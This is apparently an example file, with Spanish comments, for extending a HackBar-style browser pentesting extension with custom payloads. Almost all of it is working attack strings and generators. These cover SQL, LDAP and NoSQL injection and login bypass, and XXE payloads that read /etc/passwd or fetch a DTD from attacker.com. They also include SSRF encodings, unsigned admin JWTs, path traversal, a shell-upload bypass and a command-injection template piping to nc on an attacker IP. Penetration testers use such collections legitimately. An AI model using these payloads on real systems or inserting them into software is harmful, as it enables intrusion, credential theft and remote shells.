// EJEMPLO: Cómo agregar tus propios payloads personalizados

/**
 * Este archivo muestra cómo extender HackBar con tus propios payloads
 * Copia este archivo y renómbralo a algo como 'custom-payloads.js'
 * Luego agrégalo al manifest.json en la sección background.scripts
 */

// ============================================
// MÉTODO 1: Extender PayloadConfig directamente
// ============================================

// Agregar nueva categoría de SQL
if (typeof PayloadConfig !== 'undefined') {
  
  // Nueva categoría: LDAP Injection
  PayloadConfig.ldap = {
    basic: {
      name: 'LDAP Basic',
      description: 'Basic LDAP injection',
      generate: () => '*)(uid=*))(|(uid=*'
    },
    admin: {
      name: 'LDAP Admin',
      description: 'LDAP admin bypass',
      generate: () => '*)(|(uid=*'
    }
  };
  
  // Agregar payload personalizado a SQL
  PayloadConfig.sql.custom = {
    mySQLPayload: {
      name: 'My Custom SQL',
      description: 'My personalized SQL injection',
      generate: (tableName = 'users') => {
        return `' UNION SELECT username,password FROM ${tableName}--`;
      }
    }
  };
  
  // Agregar payloads para tu aplicación específica
  PayloadConfig.sql.myApp = {
    getUserData: {
      name: 'Get User Data',
      description: 'Extract user data from my specific app',
      generate: (userId = '1') => {
        return `' OR user_id='${userId}' AND role='admin'--`;
      }
    },
    bypassLogin: {
      name: 'Bypass Login',
      description: 'Bypass authentication in my app',
      generate: () => {
        return "admin' OR '1'='1' --";
      }
    }
  };
}

// ============================================
// MÉTODO 2: Crear funciones auxiliares
// ============================================

/**
 * Generador de payloads de NoSQL Injection
 */
function generateNoSQLPayload(type, params = {}) {
  const payloads = {
    mongoBasic: {
      username: '{"$gt":""}',
      password: '{"$gt":""}'
    },
    mongoRegex: {
      username: '{"$regex":".*"}',
      password: '{"$regex":".*"}'
    },
    mongoWhere: '{"$where":"return true"}',
    mongoNe: {
      username: '{"$ne":null}',
      password: '{"$ne":null}'
    }
  };
  
  return payloads[type] || payloads.mongoBasic;
}

/**
 * Generador de payloads de XXE (XML External Entity)
 */
function generateXXEPayload(type = 'basic') {
  const payloads = {
    basic: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>`,
    
    blind: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>
<root>test</root>`,
    
    parameter: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
%dtd;]>
<root>&send;</root>`
  };
  
  return payloads[type] || payloads.basic;
}

/**
 * Generador de payloads de SSRF (Server-Side Request Forgery)
 */
function generateSSRFPayload(target = 'localhost', port = '80') {
  const encodings = {
    decimal: target.split('').map(c => c.charCodeAt(0)).join('.'),
    hex: '0x' + target.split('').map(c => c.charCodeAt(0).toString(16)).join(''),
    octal: '0' + target.split('').map(c => c.charCodeAt(0).toString(8)).join('0')
  };
  
  return [
    `http://${target}:${port}/`,
    `http://${encodings.decimal}:${port}/`,
    `http://${encodings.hex}:${port}/`,
    `http://127.0.0.1:${port}/`,
    `http://[::1]:${port}/`,
    `http://localhost:${port}/`,
    `file:///etc/passwd`,
    `dict://${target}:${port}/`,
    `gopher://${target}:${port}/_`
  ];
}

/**
 * Generador de payloads de JWT
 */
function generateJWTPayload(type = 'none') {
  const header = { alg: type, typ: "JWT" };
  const payload = { 
    sub: "admin",
    name: "Admin User",
    iat: Math.floor(Date.now() / 1000),
    exp: Math.floor(Date.now() / 1000) + 3600,
    role: "admin"
  };
  
  const base64Header = btoa(JSON.stringify(header)).replace(/=/g, '');
  const base64Payload = btoa(JSON.stringify(payload)).replace(/=/g, '');
  
  return `${base64Header}.${base64Payload}.`;
}

/**
 * Generador de payloads de Path Traversal
 */
function generatePathTraversalPayload(depth = 5, file = 'etc/passwd') {
  const traversals = [];
  const base = '../'.repeat(depth);
  
  // Variaciones de encoding
  traversals.push(base + file); // Basic
  traversals.push(base.replace(/\.\./g, '%2e%2e') + file); // URL encoded
  traversals.push(base.replace(/\.\./g, '..%2f') + file); // Mixed
  traversals.push(base.replace(/\//g, '\\') + file.replace(/\//g, '\\')); // Windows
  traversals.push(base.replace(/\.\./g, '....//') + file); // Double encoding
  
  return traversals;
}

// ============================================
// MÉTODO 3: Integración con background.js
// ============================================

/**
 * Para usar estos payloads personalizados, agrega esto a background.js
 * o crea un nuevo manejador de mensajes
 */
if (typeof browser !== 'undefined' && browser.runtime) {
  browser.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === 'customPayload') {
      let result = '';
      
      switch (message.type) {
        case 'nosql':
          result = generateNoSQLPayload(message.subtype, message.params);
          break;
        case 'xxe':
          result = generateXXEPayload(message.subtype);
          break;
        case 'ssrf':
          result = generateSSRFPayload(message.target, message.port);
          break;
        case 'jwt':
          result = generateJWTPayload(message.algorithm);
          break;
        case 'pathtraversal':
          result = generatePathTraversalPayload(message.depth, message.file);
          break;
      }
      
      sendResponse(result);
      return true;
    }
  });
}

// ============================================
// MÉTODO 4: Payloads específicos de tu organización
// ============================================

/**
 * Ejemplo: Payloads para aplicación específica de tu empresa
 */
const MyCompanyPayloads = {
  // Payloads para el sistema de autenticación
  auth: {
    bypassSession: () => {
      return "session_id=admin' OR '1'='1";
    },
    elevatePrivileges: (userId) => {
      return `user_id=${userId}&role=admin&token=bypass`;
    }
  },
  
  // Payloads para el API interno
  api: {
    adminEndpoint: () => {
      return "/api/v1/admin?debug=true&bypass_auth=1";
    },
    dataExfiltration: (table) => {
      return `/api/v1/export?table=${table}&format=json&all=true`;
    }
  },
  
  // Payloads para funcionalidades específicas
  features: {
    uploadBypass: () => {
      return "filename=shell.php.jpg&type=image/jpeg";
    },
    raceCondition: (count = 100) => {
      // Generar múltiples requests para race condition
      return Array(count).fill({
        method: 'POST',
        url: '/api/transfer',
        data: 'amount=1000&to=attacker'
      });
    }
  }
};

// ============================================
// MÉTODO 5: Plantillas reutilizables
// ============================================

/**
 * Función para crear payloads basados en plantillas
 */
function createPayloadTemplate(template, replacements = {}) {
  let result = template;
  
  for (const [key, value] of Object.entries(replacements)) {
    result = result.replace(new RegExp(`\\{${key}\\}`, 'g'), value);
  }
  
  return result;
}

// Ejemplos de uso:
const templates = {
  sqlUnion: "' UNION SELECT {columns} FROM {table}--",
  xssAttribute: '"><script>alert({value})</script>',
  commandInjection: '; {command} | nc {attacker_ip} {port}',
  ldapInjection: '*)(uid={uid}))(|(uid=*',
  ssti: '{{config.items()}}'
};

// Uso:
// const payload = createPayloadTemplate(templates.sqlUnion, {
//   columns: '1,2,3,username,password',
//   table: 'users'
// });

// ============================================
// EXPORTAR TODO
// ============================================

if (typeof module !== 'undefined' && module.exports) {
  module.exports = {
    generateNoSQLPayload,
    generateXXEPayload,
    generateSSRFPayload,
    generateJWTPayload,
    generatePathTraversalPayload,
    MyCompanyPayloads,
    createPayloadTemplate,
    templates
  };
}

/**
 * INSTRUCCIONES DE USO:
 * 
 * 1. Copia este archivo a tu proyecto
 * 2. Renómbralo (ej: 'my-custom-payloads.js')
 * 3. Edita manifest.json y agrega tu archivo:
 *    "background": {
 *      "scripts": [
 *        "config/payloads.js",
 *        "utils/encoding.js",
 *        "my-custom-payloads.js",  <-- TU ARCHIVO
 *        "background.js"
 *      ]
 *    }
 * 4. Agrega botones en popup.html para tus payloads:
 *    <button class="btn btn-payload" 
 *            data-action="customPayload" 
 *            data-type="nosql">
 *        NoSQL Injection
 *    </button>
 * 5. Maneja el evento en popup.js si es necesario
 */
